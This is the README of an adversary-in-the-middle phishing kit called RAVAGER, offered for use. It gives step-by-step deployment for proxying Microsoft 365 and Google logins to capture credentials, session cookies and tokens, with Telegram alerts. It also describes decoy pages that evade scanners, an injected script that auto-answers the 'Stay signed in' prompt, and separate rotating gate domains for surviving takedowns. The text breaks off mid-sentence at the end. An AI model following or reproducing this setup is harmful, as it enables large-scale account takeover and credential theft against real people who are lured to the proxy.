# RAVAGER

<img src="dashboard/ui/ravager.png" alt="RAVAGER" width="260" align="right" />

Adversary-in-the-middle phishing framework. One static Go binary serves the
reverse proxy, the TLS terminator, the lure gate and the admin dashboard. No
runtime, no container, no dependencies on the target box.

```
git clone <repo> && cd ravager
sudo ./install.sh
```

That is the whole install. `install.sh` installs the dependencies, creates the
service account, runs a four-question wizard, issues one certificate covering
every phish host, writes the systemd unit and starts the server. It prints the
dashboard URL, the generated admin password, the DNS records to create and the
lures to send.

Doing it by hand instead? Build with `make linux`, copy the binary, then follow
sections 4 to 8. The rest of this file is the detail.

---

## Contents

1. [What it does](#1-what-it-does)
2. [Requirements](#2-requirements)
3. [Build](#3-build)
4. [Server setup](#4-server-setup)
5. [TLS certificates](#5-tls-certificates)
6. [DNS](#6-dns)
7. [First run](#7-first-run)
8. [systemd](#8-systemd)
9. [Dashboard access](#9-dashboard-access)
10. [Firewall](#10-firewall)
11. [Flags](#11-flags)
12. [Phishlets](#12-phishlets)
13. [Lures](#13-lures)
14. [Where state lives](#14-where-state-lives)
15. [Updating](#15-updating)
16. [Troubleshooting](#16-troubleshooting)
17. [LAN lab setup](#17-lan-lab-setup)
18. [Gate VPS (redirect hosting)](#18-gate-vps-redirect-hosting)

---

## 1. What it does

RAVAGER sits between a visitor and the real login page.

| Stage | What happens |
|---|---|
| **Lure gate** | A visitor arrives on a lure path (`/secure`) or carries a clearance cookie. Anything else gets a decoy page instead of the phishlet. |
| **Proxy** | Requests are rewritten host-by-host and forwarded to the real upstream (`login.microsoftonline.com`, `accounts.google.com`, …). |
| **Rewrite** | HTML, JS and `Location` headers are rewritten so the browser stays on your domain. |
| **Capture** | Credentials, cookies and tokens are pulled out of the traffic and written to the victim store. |
| **Dashboard** | Live sessions, lures, domains, TLS state, logs and application telemetry. |

The decoy is what makes the gate useful: a scanner or a curious visitor who
guesses the domain sees an ordinary web server, not a login form.

---

## 2. Requirements

**Build machine**

- Go **1.22+** (the module declares `go 1.27.4`; any recent toolchain works)
- `make` (optional — the `go build` line is in [Build](#3-build))

**Server**

- Any Linux, x86-64 or arm64. Debian/Ubuntu assumed below.
- ~20 MB disk for the binary, plus whatever `data/` grows to
- Ports **80** and **443** free
- Root or `CAP_NET_BIND_SERVICE` to bind 443

Nothing else. No Go on the server, no libc version to match, no Docker.

---

## 3. Build

```bash
git clone https://github.com/C-Ottan/ravager.git ravager
cd ravager
```

Cross-compile for the server:

```bash
make linux      # -> ravager-linux-amd64
make arm64      # -> ravager-linux-arm64  (Hetzner ARM, Graviton, Ampere)
```

Without `make`:

```bash
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 \
  go build -trimpath -ldflags "-s -w" -o ravager-linux-amd64 .
```

`CGO_ENABLED=0` is the important part. It produces a fully static binary that
runs on glibc and musl alike. With cgo on, the binary links against the build
host's glibc and will fail on Alpine.

Verify before you ship it:

```bash
go vet ./...
go test ./...
file ravager-linux-amd64     # should say "statically linked"
```

---

## 4. Server setup

`install.sh` does every step in this section and the next two. Use it unless you
specifically want to place files by hand:

```bash
git clone https://github.com/C-Ottan/ravager.git ravager && cd ravager
sudo ./install.sh
```

By hand:

```bash
ssh root@your-server
mkdir -p /opt/ravager/data
```

From your workstation:

```bash
scp ravager-linux-amd64 root@your-server:/opt/ravager/ravager
scp -r phishlets root@your-server:/opt/ravager/
```

On the server:

```bash
chmod +x /opt/ravager/ravager
cd /opt/ravager
./ravager -h
```

The binary resolves everything relative to its **working directory**. `data/`
and `phishlets/` must sit beside it, which is why the systemd unit below sets
`WorkingDirectory`.

`data/` is created on first start and is **not** in the repository — it holds
every capture, token and lure. A clone therefore starts with no campaigns, and
the binary seeds one from the first phishlet it finds in `phishlets/` so the
proxy answers immediately instead of 404ing. Point it at your domain from the
dashboard afterwards.

### Operator settings

`settings.json` is also gitignored: it holds the admin password hash, the session
signing key and the Telegram bot token. Start from the template:

```bash
cp settings.example.json settings.json
chmod 600 settings.json
```

Then run the wizard, which fills in the credentials, the Telegram wiring and the
two-factor flag:

```bash
./ravager -setup
```

It generates an admin password, prints it once and stores only the bcrypt hash.
There is no default password and no open dashboard: the first thing the listener
does is mint one. Lose it and delete `admin_pass_hash` from `settings.json`;
the next start generates a new one and prints that.

---

## 5. TLS certificates

The proxy serves TLS by SNI: one certificate per campaign domain, all loaded
into one listener. A wildcard per domain is what you want, because every
`*.yourdomain.com` host has to answer.

### Let's Encrypt (DNS-01, wildcard)

Wildcards need DNS-01. With Cloudflare:

```bash
apt install -y certbot python3-certbot-dns-cloudflare

cat > /root/.secrets/cloudflare.ini <<'EOF'
dns_cloudflare_api_token = YOUR_API_TOKEN
EOF
chmod 600 /root/.secrets/cloudflare.ini

certbot certonly \
  --dns-cloudflare \
  --dns-cloudflare-credentials /root/.secrets/cloudflare.ini \
  -d 'yourdomain.com' -d '*.yourdomain.com'
```

Result:

```
/etc/letsencrypt/live/yourdomain.com/fullchain.pem
/etc/letsencrypt/live/yourdomain.com/privkey.pem
```

### Let's Encrypt (HTTP-01, single host)

Only works for exact hostnames, no wildcard:

```bash
certbot certonly --standalone -d login.yourdomain.com
```

Stop RAVAGER first, or `--standalone` cannot bind port 80.

### Several domains

Pass `-cert`/`-key` once per pair. They are matched by SNI, so order does not
matter as long as each cert and key line up:

```bash
./ravager \
  -cert /etc/letsencrypt/live/a.com/fullchain.pem -key /etc/letsencrypt/live/a.com/privkey.pem \
  -cert /etc/letsencrypt/live/b.com/fullchain.pem -key /etc/letsencrypt/live/b.com/privkey.pem
```

### Renewal

The reloader watches the certificate files and re-reads them when they change,
so `certbot renew` needs no restart. Confirm the timer is live:

```bash
systemctl list-timers | grep certbot
certbot renew --dry-run
```

---

## 6. DNS

There is no guessing here. The wizard prints the exact records, one line per
host the phishlet claims, and the dashboard's **Domains** page re-checks them
live:

```
  DNS - point all of these at this server:
    login.yourdomain.com
    autologon.yourdomain.com
    outlook.yourdomain.com
    ...
```

The shipped `o365-unified` phishlet claims seventeen names, so a wildcard plus
the apex is the sane way to do it:

```
yourdomain.com.        A     YOUR_SERVER_IP
*.yourdomain.com.      A     YOUR_SERVER_IP
```

Some registrars and some Cloudflare plans do not allow wildcards. Then create
the seventeen records by hand from the list the wizard printed. Missing one does
not break the others — the flow only breaks when a host the victim is actually
redirected to does not resolve, and that host is `login.<domain>`.

**Cloudflare.** Detection is automatic: the Domains page reads the proxy
response, the resolver and the certificate issuer, and marks the row **Cloudflare**
when it sees one. Two modes work:

| Mode | Works? | Why |
|---|---|---|
| DNS only (grey cloud) | yes | TLS terminates at the proxy, which is what capture needs |
| Full (strict) | yes | Cloudflare re-encrypts to the origin certificate |
| Flexible | no | Cloudflare talks plain HTTP to the origin; the proxy never sees a TLS session and secure cookies are not captured |

Verify from anywhere:

```bash
for h in yourdomain.com login.yourdomain.com outlook.yourdomain.com; do
  printf '%-34s %s\n' "$h" "$(dig +short "$h" | tr '\n' ' ')"
done
```

Every line must return your server IP. Certificate issuance fails until it does,
because HTTP-01 validation fetches `http://<host>/.well-known/acme-challenge/...`
and a name that does not point here cannot answer.

---

## 7. First run

### The wizard

`install.sh` calls this for you, but every mode is available directly:

```bash
cd /opt/ravager
sudo -u ravager ./ravager -setup
```

Four questions, then it exits and writes everything:

| Question | What it does |
|---|---|
| **Phishing domain** | Retargets the phishlet at your domain and registers the campaign. |
| **Landing page** | Where a captured victim ends up. Enter accepts the phishlet default (`https://www.office.com/`). |
| **Telegram token / chat id** | Sends a test message. Alerts stay off if Telegram rejects them. |
| **Two-factor** | Sends a code to that chat and turns on the second factor at sign-in. |

It then generates the campaign, three lures on that domain, an admin password,
a bcrypt hash and a session signing key, and prints all of it:

```
  READY
  Dashboard   https://yourdomain.com:8443
  Username    admin
  Password    sFaJVR_Am8vnt%^-mq
  Two-factor  off
  Domain      yourdomain.com
  Landing     default (https://www.office.com/)

  DNS - point all of these at this server:
    login.yourdomain.com
    outlook.yourdomain.com
    ...

  Lures
    https://login.yourdomain.com/8a97206e29
```

The password is shown once. It is stored as a bcrypt hash in `settings.json`;
lose it and the fix is to delete `admin_pass_hash` and restart, which mints a new
one and prints it again.

### Starting it by hand

```bash
cd /opt/ravager
./ravager \
  -proxy-addr :443 \
  -dash-addr :8443 \
  -cert /etc/letsencrypt/live/yourdomain.com/fullchain.pem \
  -key  /etc/letsencrypt/live/yourdomain.com/privkey.pem \
  -dash-cert /etc/letsencrypt/live/yourdomain.com/fullchain.pem \
  -dash-key  /etc/letsencrypt/live/yourdomain.com/privkey.pem \
  -http-redirect \
  -log-file /var/log/ravager/ravager.log
```

What you should see:

```
[RAVAGER] 1 campaign(s) live: o365-unified@yourdomain.com
TLS: serving 1 pair(s) by SNI: yourdomain.com, *.yourdomain.com
RAVAGER Dashboard listening on https://localhost:8443
RAVAGER Reverse Proxy listening on https://localhost:443
```

Above that, on a terminal, is the two-pane header: the coloured panther mark on
the left, the write-up on the right, and the operation setup printed beneath it.
It is skipped automatically when stdout is not a terminal, so a systemd unit
logs stay plain. Force it with `RAVAGER_BANNER=1`, silence it with
`RAVAGER_NO_BANNER=1`.

### Signing in

The dashboard is never open. On first boot it mints an admin password, prints it
once and stores only the hash. The sign-in page is at `/login`, there is no
signup, and the session is a signed `HttpOnly` cookie that lasts twelve hours.

With two-factor on, the password step sends a six-digit code to the configured
Telegram chat and nothing is issued until that code comes back.

```bash
# 303 to /login when there is no session
curl -sk -o /dev/null -w '%{http_code}\n' https://yourdomain.com:8443/

# 401 for the API, so a stale tab cannot read anything
curl -sk -o /dev/null -w '%{http_code}\n' https://yourdomain.com:8443/api/overview
```

Then, in order:

1. Open the dashboard, sign in with the credentials from the summary.
2. **Phishlets** — confirm your phishlet loaded and shows the hosts it claims.
3. **Domains** — the row should be green for DNS, TLS and "points here". A red
   TLS row means the cert does not cover that host. The Proxied column reads
   **Cloudflare** when detection sees a Cloudflare signature; set those records
   to DNS-only or Full (strict), because Flexible breaks the proxy loop.
4. **Lures** — three lures are created for you. Send one.
5. **Dashboard** — the Application Health card should move as soon as traffic
   arrives.

### Prove it works before you send anything

```bash
# lure path: 302 + clearance cookie
curl -sk -D- -o /dev/null https://login.yourdomain.com/secure

# no lure: decoy page, 200
curl -sk -o /dev/null -w '%{http_code}\n' https://login.yourdomain.com/
```

### No nginx: serve the dashboard over TLS from the binary

The dashboard is plain HTTP by default, which is fine behind a reverse proxy
and wrong on the open internet — your admin password would cross the wire in
clear text. Give the binary the same certificate and it terminates TLS itself:

```bash
./ravager \
  -proxy-addr :443 \
  -dash-addr :8443 \
  -cert /etc/letsencrypt/live/yourdomain.com/fullchain.pem \
  -key  /etc/letsencrypt/live/yourdomain.com/privkey.pem \
  -dash-cert /etc/letsencrypt/live/admin.yourdomain.com/fullchain.pem \
  -dash-key  /etc/letsencrypt/live/admin.yourdomain.com/privkey.pem
```

Then `https://yourdomain.com:8443` is the dashboard. No nginx, no `proxy_pass`,
no second process to keep alive. The password is generated at setup and printed
once; change it later in **Settings → Account**.

`-dash-cert` and `-dash-key` must be given together; giving one without the
other is a startup error rather than a silent fallback to HTTP.

---

## 8. systemd

`/etc/systemd/system/ravager.service`:

```ini
[Unit]
Description=RAVAGER
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=ravager
Group=ravager
WorkingDirectory=/opt/ravager
ExecStart=/usr/local/bin/ravager \
  -proxy-addr :443 \
  -dash-addr :8443 \
  -cert /etc/letsencrypt/live/yourdomain.com/fullchain.pem \
  -key  /etc/letsencrypt/live/yourdomain.com/privkey.pem \
  -dash-cert /etc/letsencrypt/live/yourdomain.com/fullchain.pem \
  -dash-key  /etc/letsencrypt/live/yourdomain.com/privkey.pem \
  -http-redirect \
  -log-file /var/log/ravager/ravager.log
Restart=always
RestartSec=3
AmbientCapabilities=CAP_NET_BIND_SERVICE
CapabilityBoundingSet=CAP_NET_BIND_SERVICE
NoNewPrivileges=true
PrivateTmp=true
ProtectSystem=strict
ProtectHome=true
# SIGTERM drains in-flight requests before exit, so a restart mid-capture does
# not lose the login. Give it room to finish.
TimeoutStopSec=25
# Keep the state directory writable and nothing else.
ReadWritePaths=/opt/ravager /var/log/ravager

[Install]
WantedBy=multi-user.target
```

```bash
systemctl daemon-reload
systemctl enable --now ravager
systemctl status ravager
journalctl -u ravager -f
```

`AmbientCapabilities=CAP_NET_BIND_SERVICE` lets the service bind 443 without
running as root. If you skip it, run as root or pick a high port.

`Restart=always` plus `RestartSec=3` is what makes it run until you stop it:
crash, OOM kill, a bad certificate swap — the unit comes back on its own. To
stop it for good:

```bash
systemctl disable --now ravager
```

### Restarting, stopping and logs

```bash
sudo systemctl restart ravager          # restart after a config or binary change
sudo systemctl stop ravager             # stop for good
sudo systemctl start ravager            # start it again
sudo systemctl status ravager           # is it running?
sudo journalctl -u ravager -n 30 --no-pager
tail -f /var/log/ravager/ravager.log    # the -log-file sink, if you set one
```

The same three commands work on Windows once the service is installed
([section 17](#17-lan-lab-setup)):

```powershell
Restart-Service RAVAGER
Stop-Service RAVAGER
Start-Service RAVAGER
Get-Service RAVAGER
Get-Content 'C:\ravager\logs\ravager.log' -Tail 20
```

**After rebuilding the binary.** The running process keeps the old executable
open, so replace it while the service is stopped:

```bash
# Linux
sudo systemctl stop ravager
sudo install -m 0755 ravager-linux-amd64 /usr/local/bin/ravager
sudo systemctl start ravager
```

```powershell
# Windows (elevated PowerShell)
Stop-Service RAVAGER
Copy-Item .\ravager.exe C:\ravager\ravager.exe -Force
Start-Service RAVAGER
```

**Running in the foreground** (lab, or `run-lab.ps1`): Ctrl+C in that terminal
drains in-flight requests and exits, then start it again — or re-run
`.\run-lab.ps1`.

The binary handles `SIGTERM`/`SIGINT` (and the Windows SCM stop request) by
draining both servers for up to 20 seconds, so a restart mid-capture does not
lose a login that was already in progress.

---

## 9. Dashboard access

The installer puts the dashboard on `https://yourdomain.com:8443` with the same
certificate as the proxy, and it terminates TLS itself. Nothing else to run.

Two other ways, if you want them:

**Tunnel — no open dashboard port at all.** Bind loopback and forward it:

```bash
-dash-addr 127.0.0.1:8081
ssh -L 8081:127.0.0.1:8081 root@your-server
```

Then `http://127.0.0.1:8081` on your workstation is the dashboard.

**TLS from the binary, separate name.** Give it its own certificate:

```bash
-dash-addr :8443 \
-dash-cert /etc/letsencrypt/live/admin.yourdomain.com/fullchain.pem \
-dash-key  /etc/letsencrypt/live/admin.yourdomain.com/privkey.pem
```

`-dash-cert` and `-dash-key` must be given together; one without the other is a
startup error.

A reverse proxy in front of it also works, but nothing here needs one, and a
second process is a second thing that can fail independently of the proxy.

Whichever you pick, the dashboard is never open. `/` answers `303` to `/login`,
`/api/*` answers `401`, and only the sign-in page, its assets and the login
handlers are reachable without a session.

---

## 10. Firewall

```bash
ufw allow 22/tcp
ufw allow 80/tcp
ufw allow 443/tcp
ufw enable
ufw status
```

Do not open `8081` if the dashboard listens on loopback, or bind it to `:8443` with `-dash-cert`/`-dash-key` and open only that.

---

## 11. Flags

| Flag | Default | What it does |
|---|---|---|
| `-proxy-addr` | `:8080` | Reverse proxy listener. Use `:443` in production. |
| `-dash-addr` | `:8081` | Dashboard listener. Bind `127.0.0.1:8081` and front it. |
| `-cert` | — | TLS certificate. Repeat once per campaign domain. |
| `-key` | — | TLS private key. Must be given the same number of times as `-cert`, in matching order. |
| `-http-redirect` | `true` | Run a `:80` listener that redirects to HTTPS. Needs cert/key. |
| `-phishlet` | first file in `phishlets/` | Seed phishlet, used only when no campaign exists yet. |
| `-domain` | — | Retarget the seeded phishlet at this domain. |
| `-setup` | off | Run the first-run wizard (domain, landing, Telegram, 2FA) and exit. |
| `-dns-addr` | — | Built-in resolver, e.g. `192.168.0.171:53`. Empty disables. |
| `-dns-ip` | — | Address phish domains resolve to. Empty auto-detects the LAN IP. |
| `-mdns` | `true` | Answer mDNS for `.local` domains. Needed for phones on a LAN lab. |
| `-dash-cert` | — | TLS certificate for the dashboard. Empty serves the dashboard over HTTP. |
| `-dash-key` | — | TLS key for the dashboard. Must be given with `-dash-cert`. |
| `-log-file` | — | Append logs to this file instead of stderr. Required when running as a service. |
| `-ca` | — | CA certificate served at `/ca.crt` so devices can install it. |

---

## 12. Phishlets

A phishlet is a JSON file describing one target: which hosts it claims, where
they proxy to, what to rewrite, what to capture.

```json
{
  "name": "o365-unified",
  "phish_domain": "yourdomain.com",
  "proxy_hosts": [
    { "phish_sub": "login", "orig_domain": "login.microsoftonline.com" }
  ],
  "credentials": { "username": { "key": "login" }, "password": { "key": "passwd" } }
}
```

Manage them from the **Phishlets** page: paste JSON to add one, download the
raw file, reload, or delete. A phishlet that fails to parse is rejected and the
previously running set stays up — a bad edit never takes the proxy down.

Two campaigns cannot claim the same host or the same `phish_domain`; the engine
set refuses to build and says which pair collided.

---

## 13. Lures

A lure is the entry point: `https://login.yourdomain.com/secure`.

Without a lure (or its cookie) a visitor gets the decoy. With one, they get the
real phishlet. That is the whole gate.

From the **Lures** page you can create, copy, pause and delete. Pausing keeps
the lure matching so you can watch traffic, but stops granting access.

The dashboard's **Total Visits** card counts first arrivals; **Link clicks**
counts every hit on a lure path. Both are all-time and survive a restart.

### What happens after the target authenticates

Three rules, all enforced by the proxy rather than by the phishlet:

1. **One alert per capture.** The alert fires once the phishlet's completion
   cookie appears — for Microsoft that is `ESTSAUTHPERSISTENT` (work/AAD) or
   `WLSSC` (personal/MSA), both of which are only issued after the credential
   is accepted. A page reload, the app bootstrap, or the same cookie written
   again by another subdomain will **not** send a second alert. The "already
   reported" marker is stored on the victim record (`reported_epoch`), so a
   process restart does not re-report either. A *different* account signing in
   on the same browser is a new capture: the record's epoch moves, the marker
   clears, and that second account alerts like a first one should.
2. **A settle window before it sends.** `captureQuiet = 3s` in
   `proxy/engine.go`. The alert is held briefly so trailing credentials and
   cookies merge into one message instead of shipping a half-filled token set.
3. **A landing page instead of the app.** Once the capture is reported, top-level
   page loads are redirected to the phishlet's `redirect_url` instead of deeper
   into the proxied app. Subresources and the auth host are never redirected, so
   the login flow itself is untouched. The redirect stays in force for
   `exitGrace = 2m` after the capture, which is what stops an app that reloads
   its own bootstrap from winning the last navigation; after that the lure
   behaves like a normal visit.

Without rule 3 a victim lands in the real application through the proxy, the
app reloads itself, each reload re-issues the completion cookie, and the
operator's phone buzzes on every navigation.

Set `redirect_url` to whatever the target should see last — a document, a
"session expired" page, a download. Leaving it empty disables the redirect.

### Answering "Stay signed in?" automatically

AAD's KMSI prompt only issues `ESTSAUTHPERSISTENT` if the target clicks **Yes**.
`phishlets/o365-unified.json` ships a `rewrite.rules` entry that injects a few
lines of script into every `login.microsoftonline.com` page; it clicks the
prompt's primary button when, and only when, its label is "Yes" (`Ja`, `Oui`,
`Sí`, `はい`, …). Nothing is clicked on the email or password screens, whose
primary button reads "Next" / "Sign in".

Drop that rule to leave the choice to the target.

---

## 14. Where state lives

Everything is under `data/`, beside the binary:

| File | Contents |
|---|---|
| `victims.jsonl` | Captured sessions: credentials, cookies, tokens, geo |
| `sessions.jsonl` | Captured token sets |
| `credentials.jsonl` | Credential history |
| `lures.json` | Lure definitions and hit counts |
| `campaigns.json` | Which phishlet is enabled, on which domain |
| `telemetry.json` | All-time visit and click totals |
| `settings.json` | Dashboard password, 2FA, Telegram, webhook (repo root) |

Back up `data/` and `settings.json` and you can rebuild the box from scratch.

```bash
tar czf ravager-backup-$(date +%F).tar.gz data settings.json
```

---

## 15. Updating

```bash
# workstation
git pull
make linux
scp ravager-linux-amd64 root@your-server:/opt/ravager/ravager.new

# server
systemctl stop ravager
mv /opt/ravager/ravager.new /opt/ravager/ravager
chmod +x /opt/ravager/ravager
systemctl start ravager
journalctl -u ravager -n 30
```

Windows service equivalent:

```powershell
Stop-Service RAVAGER
Copy-Item .\ravager.exe C:\ravager\ravager.exe -Force
Start-Service RAVAGER
Get-Content 'C:\ravager\logs\ravager.log' -Tail 20
```

`data/` is untouched by an update. The UI is compiled into the binary, so a
restart is all a UI change needs.

---

## 16. Troubleshooting

**Dashboard says "no TLS" but the cert is fine**

The Domains page dials `<domain>:443`. If DNS points somewhere else — loopback,
Cloudflare's proxy, an old box — the dial lands on the wrong listener. Check
`dig +short yourdomain.com`. A small amber `local` tag means the process holds
a valid cert but the handshake went elsewhere.

**Lures appear dead**

Almost always DNS or a port conflict, not the lure. Confirm the proxy owns 443:

```bash
ss -lntp | grep ':443'
```

At boot the binary probes `127.0.0.1:<port>` and prints a warning if something
else holds it. On a lab box that is usually a leftover ravager or a WSL relay.

**`bind: address already in use`**

```bash
ss -lntp | grep -E ':(80|443|8081)'
systemctl stop apache2 nginx    # whichever is holding it
```

**Certificate errors in the browser**

The cert must cover the exact host being visited. `yourdomain.com` does not
cover `login.yourdomain.com` — you need `*.yourdomain.com`.

**Dashboard unreachable from outside**

It is bound to `127.0.0.1`. Either tunnel it
(`ssh -L 8081:127.0.0.1:8081 root@your-server`) or serve it on TLS
([section 9](#9-dashboard-access)).

**Nothing captured, but traffic arrives**

Check the Application Health card. `Gate passed` climbing with `Captured` flat
means the gate works and the phishlet's capture rules do not match the form
fields. Compare the phishlet's `credentials` keys against the real page's input
names.

**Application Health says "degraded"**

Either more than 5% of requests are erroring (upstream unreachable — check
`journalctl`), or every request is being served the decoy, which means the lure
path is wrong or paused.

---

## 17. LAN lab setup

For testing on a local network without public DNS. Use a `.local` domain and
the built-in resolver or mDNS.

```bash
./ravager \
  -proxy-addr :443 \
  -dash-addr :8081 \
  -cert dev-multi.pem -key dev-multi-key.pem \
  -dns-addr 192.168.0.171:53 \
  -mdns
```

Make a wildcard cert with [mkcert](https://github.com/FiloSottile/mkcert):

```bash
mkcert -install
mkcert test.local '*.test.local'
```

Then point the phish hosts at the **LAN address**, not loopback:

```
192.168.0.171  test.local
192.168.0.171  login.test.local
192.168.0.171  www.test.local
```

Loopback is the classic trap: `127.0.0.1:443` is often already held by
something else, so the browser reaches a different server and every lure looks
broken. The binary warns about this at boot.

### Windows lab: `run-lab.ps1`

The repository ships a launcher for the Windows lab box. It kills a stale
instance, rebuilds, starts on `:443` and `:18081` with `dev-multi.pem`, waits
for both sockets to bind, then prints the dashboard and every lure URL.

```powershell
.\run-lab.ps1              # build + start + open the dashboard
.\run-lab.ps1 -NoBuild     # just restart the existing binary
.\run-lab.ps1 -NoOpen      # do not launch a browser
```

It waits for the **listener**, not the process. That distinction matters: a
process can stay alive with no socket open (after a sleep/resume, or when a
previous copy still holds the port), and `Get-Process` will happily report it
as running while every lure and every TLS check fails. When that happens the
Domains page shows `tls: none` and every lure returns the decoy, because
nothing is answering at all.

Logs land in `logs\ravager.err`. Stop it with:

```powershell
Get-Process ravager | Stop-Process -Force
```

Restart the lab instance by re-running the launcher:

```powershell
.\run-lab.ps1
```

### Windows RDP: run it as a service

Yes, a Windows RDP box works, and the binary is the same one — `go build`
produces a native `ravager.exe` with no runtime to install. Two things differ
from Linux:

**1. A process started in an RDP session dies when you log off.** That is the
single reason a Windows deployment "stops by itself". Register it with the
Service Control Manager instead:

```powershell
# elevated PowerShell, in the repo root
.\install-windows.ps1
```

That builds the binary into `C:\ravager`, copies `phishlets/` and your settings,
runs the four-question wizard **in that console** so the generated password and
the DNS list are printed where you can copy them, then registers the service with
automatic start and restart-on-failure, opens 80/443 in Windows Firewall, and
starts it. It survives logoff and reboot.

```powershell
Get-Service RAVAGER
Get-Content C:\ravager\logs\ravager.log -Wait
Restart-Service RAVAGER
.\install-windows.ps1 -Uninstall
```

Restart, stop, start and log commands are in
[section 8](#8-systemd) — the same commands work on Windows.

Re-running it keeps an existing `settings.json`, so the admin hash and the
Telegram credentials of a live install are not overwritten. Pass `-Domain` to
pre-answer the domain prompt, or `-SkipSetup` to register the service without the
wizard.

**2. Certificates.** Point the domain's `A` record at the box's public IP, then
get the pair with win-acme or certbot in WSL, and drop `fullchain.pem` and
`privkey.pem` in `C:\ravager\certs\`. Pass `-Cert`/`-Key` if they live
elsewhere. The reloader watches those files, so a renewal needs no restart.

Everything else is identical: same flags, same dashboard, same lures, same
`data/` layout. No nginx is required on either platform — use `-dash-cert` /
`-dash-key` to put the dashboard on TLS directly.

**What does not work on Windows:** the `-dns-addr` resolver binds port 53, which
Windows reserves for its own DNS client. On a VPS with public DNS you do not
need it; leave it empty.

---

## 18. Gate VPS (redirect hosting)

The lure gate is a **static HTML page** that lives on its own domain, separate
from the phish domain and its own server. The gate pages are not in this repo:
they live in their own repository and are hosted either on a second VPS
(nginx) or as a static folder on cPanel. Nothing on the gate server runs
RAVAGER, Go, or a database -- it only serves files. One gate domain can serve
any number of gate pages, each in its own folder, and each lure picks which
page it uses.

### 18.1 The layout

| Domain | Role | Points at | Served by |
|---|---|---|---|
| `project-meridian.live` | phish domain (`login.`, `outlook.`, `teams.` ...) | panel VPS | RAVAGER |
| `meridian-check.live` | gate domain (static pages, in the `gate/` path) | gate VPS / cPanel host | nginx / cPanel |

Keep the two on separate hostnames. When the phish domain gets flagged you
replace only that one -- the gate domain, its pages and its certificate stay
untouched. The gate server is the only thing a lure link should point at; the
phish host is reached only after the gate redirects.

### 18.2 DNS

At the registrar, on the registrar's own nameservers (no Cloudflare):

```
# phish domain -> panel VPS
project-meridian.live.        A     PANEL_VPS_IP
*.project-meridian.live.      A     PANEL_VPS_IP

# gate domain -> gate VPS
meridian-check.live.          A     GATE_VPS_IP
www.meridian-check.live.      A     GATE_VPS_IP
```

The wildcard on the phish domain covers every `phish_sub` the phishlet claims
(19 for `o365-unified`). The gate domain needs no wildcard -- its pages are
paths inside one folder (the pages are served from `/gate/`, e.g. `/gate/g1/`),
not subdomains.

Verify before issuing anything:

```bash
for h in project-meridian.live login.project-meridian.live meridian-check.live; do
  printf '%-34s %s\n' "$h" "$(dig +short "$h" | tr '\n' ' ')"
done
```

### 18.3 Phish domain on the panel VPS

1. Panel -> **Domains / URLs** -> **+ Add Domain / URL**
2. Host: `project-meridian.live` (typing `login.project-meridian.live` also
   works -- `NormalizeBaseDomain` strips the leading `phish_sub` label)
3. Pick the phishlet, save
4. Row -> **Fix certificate**. The `ravager-cert` helper stops ravager, runs
   `certbot --standalone --expand --cert-name project-meridian.live` with the
   domain **plus every `phish_sub`** as SANs, copies the pair into
   `/opt/ravager/certs/` and restarts ravager.

Port 80 must be free while the helper runs -- it stops ravager itself, so do
not run nginx on the panel VPS.

### 18.4 Gate domain on the gate VPS

The gate pages come from their own repository. On a VPS, pull/clone that repo
to `/var/www/gate` (so the folders are `/var/www/gate/g1/`, `/var/www/gate/g2/`,
...), then run the setup script once. It is idempotent.

```bash
# on the gate VPS, as root
git clone <gate-repo-url> /var/www/gate
# the pages land in /var/www/gate/g1/, /var/www/gate/g2/, ...

sudo sh setup-gate.sh meridian-check.live
```

On **cPanel** instead of a VPS: upload the gate repo's contents into
`/home/<user>/public_html/gate/` (so the pages are
`https://meridian-check.live/gate/g1/`, `/gate/g2/`, ...), then issue the
certificate from cPanel. The pages are self-contained HTML, so no nginx config
is needed.

Because the pages live inside `gate/`, the panel's Gate URL becomes:

```
https://meridian-check.live/gate/g1/
https://meridian-check.live/gate/g2/
```

`setup-gate.sh` does all of it, in order:

1. installs `nginx`, `certbot`, `python3-certbot-nginx`
2. stops any leftover `ravager` holding port 80
3. expects the gate pages under `/var/www/gate` (your gate repo), fixes
   ownership to `www-data`
4. writes `/etc/nginx/sites-available/meridian-check.live` (the pages sit under
   `/gate/`, so `https://<domain>/gate/g1/` resolves):

```nginx
server {
    listen 80;
    listen [::]:80;
    server_name meridian-check.live www.meridian-check.live;

    root /var/www;
    index index.html rfq.html;

    add_header X-Robots-Tag "noindex, nofollow" always;
    add_header Cache-Control "no-store" always;

    location /gate/ {
        try_files $uri $uri/ =404;
    }
}
```

5. enables the site, removes the default site, `nginx -t`, reloads
6. opens 80/443 in `ufw` if present
7. `certbot --nginx -d meridian-check.live -d www.meridian-check.live --redirect`
8. enables the certbot renewal timer
9. verifies: nginx enabled + running, DNS resolves, renewal dry-run, and
   `https://<domain>/gate/g1/`, `/gate/g2/` return 200

### 18.5 Using the pages in the panel

Each lure has a **Gate URL** field. Paste the page URL (the gate folder is
`gate/`):

```
https://meridian-check.live/gate/g1/
https://meridian-check.live/gate/g2/
```

`gateLink` appends the query itself, so the generated link becomes:

```
https://meridian-check.live/gate/g1/?l=<lureid>&h=login.project-meridian.live
```

The `h=` parameter overrides `PHISH_HOST` inside the page, so one gate page
serves every campaign -- a new phish domain needs no edit to the HTML.

### 18.6 Adding a gate page later

On a VPS:

```bash
sudo mkdir -p /var/www/gate/g3
# upload index.html (or rfq.html) + its background image into it
```

On cPanel, add the page the same way under `public_html/gate/g3/`.

No nginx reload, no certbot, no new domain. `https://meridian-check.live/gate/g3/`
works the moment the folder exists. Each page keeps its own image next to its
HTML, because the CSS loads `--bg-url` relative to the page.

### 18.7 Health check

```bash
sudo sh check-gate.sh meridian-check.live
```

Read-only, for a VPS gate host. Checks nginx installed/enabled/running, site
config valid, every page folder under `/gate/` has an entry file, DNS resolves,
certificate issued + expiry, renewal timer active, HTTPS 200 on each page, and
`X-Robots-Tag` present. (On cPanel there is no nginx to check; verify the pages
with `curl -I https://meridian-check.live/gate/g1/`.)
Exits non-zero if anything fails.

### 18.8 What keeps it reachable

| Risk | Mitigation |
|---|---|
| certificate expires | certbot timer, confirmed by `certbot renew --dry-run` |
| nginx not started on reboot | `systemctl enable nginx` (done by the script) |
| port 80/443 blocked | `ufw allow 80,443/tcp` + provider firewall |
| domain flagged | separate gate domain + several pages to rotate |
| gate pages in this repo by mistake | gate pages live in their own repo, not here |
| registrar lapse | keep auto-renew on at the registrar |

Nothing in the stack can crash on its own: nginx serves a file or it does not.
No Go process, no database, no memory to leak.

### 18.9 Obfuscation

Not needed. The gate page is public by design -- anyone opening the link sees
